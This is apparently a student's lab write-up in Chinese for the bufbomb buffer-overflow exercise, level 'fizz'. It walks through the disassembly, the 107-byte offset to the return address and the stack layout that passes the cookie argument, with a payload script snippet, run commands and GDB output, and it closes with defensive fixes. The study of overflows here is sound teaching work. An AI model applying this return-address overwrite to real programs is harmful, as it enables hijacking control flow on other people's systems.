# fizz（必做）参数类型正确就代表值有效吗？

[实验五 2.2](../实验五.pdf) 指定第二关 fizz，对应[缓冲区溢出攻击实验说明](../materials/题目_缓冲区溢出攻击.pdf)的 Level 1。原题在 `getbuf` 的返回路径上做文章，要求转到 `fizz` 的代码，并让它的整数参数等于 `makecookie` 算出的 cookie 值。下面的地址、寄存器和输出来自 2026-12-26 在 SSH 服务器上对 `materials/bufbomb` 的复核。

## fizz 要收到什么参数

题目中的 `fizz` 是：

```c
void fizz(int val)
{
    if (val == cookie) {
        printf("Fizz!: You called fizz(0x%x)\n", val);
        validate(1);
    } else
        printf("Misfire: You called fizz(0x%x)\n", val);
    exit(0);
}
```

反汇编中的对应代码是：

```sh
objdump -M att --no-show-raw-insn --disassemble=fizz materials/bufbomb
```

```asm
08049402 <fizz>:
 8049402: push   %ebp
 8049403: mov    %esp,%ebp
 8049405: sub    $0x8,%esp
 8049408: mov    0x8(%ebp),%edx
 804940b: mov    0x804d1a0,%eax
 8049410: cmp    %eax,%edx
 8049412: jne    8049436 <fizz+0x34>
 8049414: sub    $0x8,%esp
 8049417: push   0x8(%ebp)
 804941a: push   $0x804b062
 804941f: call   8049060 <printf@plt>
 8049424: add    $0x10,%esp
 8049427: sub    $0xc,%esp
 804942a: push   $0x1
 804942c: call   8049dbb <validate>
 8049431: add    $0x10,%esp
 8049434: jmp    8049449 <fizz+0x47>
 8049436: sub    $0x8,%esp
 8049439: push   0x8(%ebp)
 804943c: push   $0x804b080
 8049441: call   8049060 <printf@plt>
 8049446: add    $0x10,%esp
 8049449: sub    $0xc,%esp
 804944c: push   $0x0
 804944e: call   8049130 <exit@plt>
```

`fizz` 从 `0x8(%ebp)` 读出它的第一个参数，把 `%edx` 与全局地址 `0x804d1a0` 处的 cookie 比较。相等时打印地址 `0x804b062` 处的 `"Fizz!: You called fizz(0x%x)\n"`，再用参数 1 调用 `validate`；不相等时打印 `0x804b080` 处的 `"Misfire: You called fizz(0x%x)\n"`。两个分支末尾都调用 `exit(0)`，所以无论参数对不对，进程都会正常结束；要区分结果，必须看输出的 `Fizz!` 还是 `Misfire`，以及有没有 `VALID`。

## cookie 从哪里来

程序在开头打印的 `Cookie:` 由命令行 `-u userid` 决定。用随题工具可以单独算出同一个值：

```sh
./materials/makecookie 20241003223
```

```text
0x6a64d17e
```

本次运行使用仓库 Makefile 的默认 `USER_ID=20241003223`，得到的 cookie 是 `0x6a64d17e`。原题文档给出的 userid 是 `0809NJU064`，对应的 cookie 是 `0x420e0c1b`；仓库 Makefile 的默认值是 `20241003223`。下面先按仓库默认值演示，并在后面验证 `0809NJU064`。

## 仍需先把返回地址改成 fizz

`getbuf` 的栈帧与 [smoke](../t01-smoke/README.md) 使用的是同一个程序：

```sh
objdump -M att --no-show-raw-insn --disassemble=getbuf materials/bufbomb
```

```asm
08049c3e <getbuf>:
 8049c3e: push   %ebp
 8049c3f: mov    %esp,%ebp
 8049c41: sub    $0x68,%esp
 8049c44: sub    $0xc,%esp
 8049c47: lea    -0x67(%ebp),%eax
 8049c4a: push   %eax
 8049c4b: call   8049709 <Gets>
 8049c50: add    $0x10,%esp
 8049c53: mov    $0x1,%eax
 8049c58: leave
 8049c59: ret
```

缓冲区从 `$ebp-0x67` 开始，`$ebp+4` 是保存的返回地址。因此从缓冲区开头数 107 字节（`0x6b`）后是返回地址；`Gets` 没有长度上限，可以把这段覆盖掉。把 `smoke` 的地址换成 `fizz` 的入口 `0x08049402`，并按小端序写作 `02 94 04 08`。

## 在返回地址后面安排 fizz 的参数

只把入口改成 `fizz` 还不够。`fizz` 会从 `0x8(%ebp)` 取参数，而这个位置原来属于 `test` 的栈帧，里面不是 cookie。我们需要利用 `ret` 之后紧跟着的栈空间布置参数。

`getbuf` 的 `leave` 先把 `%esp` 设为旧的 `%ebp`，再弹出四个字节作为旧的 `%ebp`，然后执行 `ret`：

1. `ret` 从旧 `%ebp+4` 取出我们写入的 `0x08049402` 送到 `%eip`，并把 `%esp` 加到旧 `%ebp+8`。
2. `fizz` 的 `push %ebp; mov %esp,%ebp` 把新的 `%ebp` 设为旧 `%ebp+4`。因此它看到的 `0x8(%ebp)` 是旧 `%ebp+12`，也就是返回地址之后两个四字节槽的第二个。
3. 旧 `%ebp+8` 处（返回地址后的第一个四字节）成为 `fizz` 的返回地址槽。两个分支都会执行 `exit(0)`，不会真的返回，所以这里放 `0` 只是占位。

以缓冲区首字节为偏移 0，整个输入布局是：

| 偏移 | 长度 | 内容 |
|---:|---:|---|
| 0–106 | 107 | 填充字节 `0x41`（`A`） |
| 107–110 | 4 | `fizz` 入口 `0x08049402`，字节 `02 94 04 08` |
| 111–114 | 4 | 占位的 `fizz` 返回地址 `0x00000000` |
| 115–118 | 4 | 参数 `val = cookie = 0x6a64d17e`，字节 `7e d1 64 6a` |

表中占位返回地址包含四个 `0x00` 字节。`Gets` 用 `getc` 逐字节读取，只在换行或文件结束时停止，不把输入中的零当作字符串结尾，所以 `hex2raw` 转换出的零字节仍会写入栈中。

[make_payload.py](make_payload.py) 就是按这个顺序拼接的：

```python
payload = b"A" * OFFSET_TO_RETURN
payload += little_endian(FIZZ)
payload += little_endian(0)
payload += little_endian(args.cookie)
```

`OFFSET_TO_RETURN` 为 107，`FIZZ` 为 `0x08049402`，`args.cookie` 来自 `--cookie`，默认是 `DEFAULT_COOKIE`。Makefile 先用 `materials/makecookie "$(USER_ID)"` 算出 `COOKIE`，再通过 `--cookie "$(COOKIE)"` 传给脚本。所以默认 make 生成的 `build/t02-fizz.hex` 中最后一个四字节是 `7e d1 64 6a`。

## 用原程序验证

```sh
cd labs/lab05
make -B build/t02-fizz.hex
materials/hex2raw < build/t02-fizz.hex > /tmp/lab05-fizz.raw
wc -c /tmp/lab05-fizz.raw
./materials/bufbomb -u 20241003223 < /tmp/lab05-fizz.raw
echo "exit=$?"
```

```text
120 /tmp/lab05-fizz.raw
Userid: 20241003223
Cookie: 0x6a64d17e
Type string:Fizz!: You called fizz(0x6a64d17e)
VALID
NICE JOB!
exit=0
```

这里的计数器是 119 字节的有效负载加上 `hex2raw` 输出末尾的一个换行（`Gets` 用它结束读入并把新行位置替换成结束零）。`Fizz!` 后面打印出的值与 cookie 相同，随后出现 `VALID` 和 `NICE JOB!`，才表示这一关成功。`exit=0` 本身并不能区分成功与失败：`fizz` 的两个分支都以 `exit(0)` 结束。

## 用 GDB 确认参数确实落在 `0x8(%ebp)`

```gdb
set pagination off
break *0x8049c50
break *0x8049408
run -u 20241003223 < /tmp/lab05-fizz.raw
x/3wx $ebp+4
continue
p/x *(unsigned int*)($ebp+8)
p/x *(unsigned int*)0x804d1a0
si
si
p/x $edx
p/x $eax
continue
```

关键输出：

```text
Breakpoint 1, 0x08049c50 in getbuf ()
0x556833c4 <_reserved+1033156>:	0x08049402	0x00000000	0x6a64d17e
Breakpoint 2, 0x08049408 in fizz ()
$1 = 0x6a64d17e
$2 = 0x6a64d17e
0x0804940b in fizz ()
0x08049410 in fizz ()
$3 = 0x6a64d17e
$4 = 0x6a64d17e
```

第一个断点停在 `Gets` 返回之后，`x/3wx $ebp+4` 显示从保存的返回地址开始的三个四字节：`0x08049402`（fizz 入口）、`0x00000000`（占位返回地址）、`0x6a64d17e`（参数）。第二个断点停在 `fizz` 取参数之前；`$ebp+8` 处的值和全局 cookie 都是 `0x6a64d17e`。执行两次 `si` 后 `%edx` 和 `%eax` 都等于 cookie，接下来的 `cmp` 会走相等分支。继续运行会打印 `Fizz!`、`VALID` 和 `NICE JOB!`。

为了看不等时怎样，用另一个 cookie 重新生成一份输入，再用同一个 userid 运行：

```sh
python3 t02-fizz/make_payload.py --cookie 0x6a64d17f --output /tmp/lab05-fizz-wrong.hex
materials/hex2raw < /tmp/lab05-fizz-wrong.hex | ./materials/bufbomb -u 20241003223
```

```text
Userid: 20241003223
Cookie: 0x6a64d17e
Type string:Misfire: You called fizz(0x6a64d17f)
```

进程仍以退出状态 0 结束，但没有 `VALID`。`fizz` 确实检查了 `val == cookie`；出错的地方在于 `getbuf` 是否能让这个栈上的参数被人为指定。把“参数是 int”或“进程没有崩溃”当作安全结论，都会漏掉这个控制流改变。

## 换用题面示例的 userid

如果按原题文档的示例改用 `0809NJU064`，它的 cookie 是上面查到的 `0x420e0c1b`。在不改 Makefile 默认值的前提下，可以这样重新生成并运行：

```sh
python3 t02-fizz/make_payload.py --cookie 0x420e0c1b --output /tmp/lab05-fizz-0809.hex
materials/hex2raw < /tmp/lab05-fizz-0809.hex | ./materials/bufbomb -u 0809NJU064
```

```text
Userid: 0809NJU064
Cookie: 0x420e0c1b
Type string:Fizz!: You called fizz(0x420e0c1b)
VALID
NICE JOB!
```

这说明 cookie 的值来自 userid，不是程序里写死的常量；换 userid 时 fizz 的输入必须改用对应的 cookie。仓库把当前学号 `20241003223` 作为默认 userid，并用于全部 Lab5 关卡；题面里的 `0809NJU064` 也作为示例保留，它在本关同样通过。两者不要求统一。

## 这一关的防线在哪里

根因仍是 `getbuf` 调用的 `Gets` 不检查缓冲区大小：107 字节的填充就能覆盖保存的返回地址，再往后的栈内容又可以被安排成 `fizz` 的参数。只检查 `fizz` 的参数类型没有意义；值比较 `val == cookie` 也不能阻止别人先改写控制流和栈参数。

可用的加固方向与上一关相同：用带长度参数的输入函数并检查长度、用栈金丝雀检测越界写、用 PIE 和 ASLR 降低写死地址的可靠性、用 NX 阻止执行栈上的注入代码。需要注意，本题跳转到的是程序已有的 `fizz` 代码，栈上的内容只是数据和参数，所以单靠 NX 不能阻止这种攻击；禁止改写返回地址需要栈保护或控制流完整性等机制。对这份程序而言，最直接的修复仍然是替换不受限的 `Gets` 并在复制前检查长度。

[源码](make_payload.py) · [配套说明](../details/t02-fizz.md) · [上题](../t01-smoke/README.md) · [实验目录](../README.md)
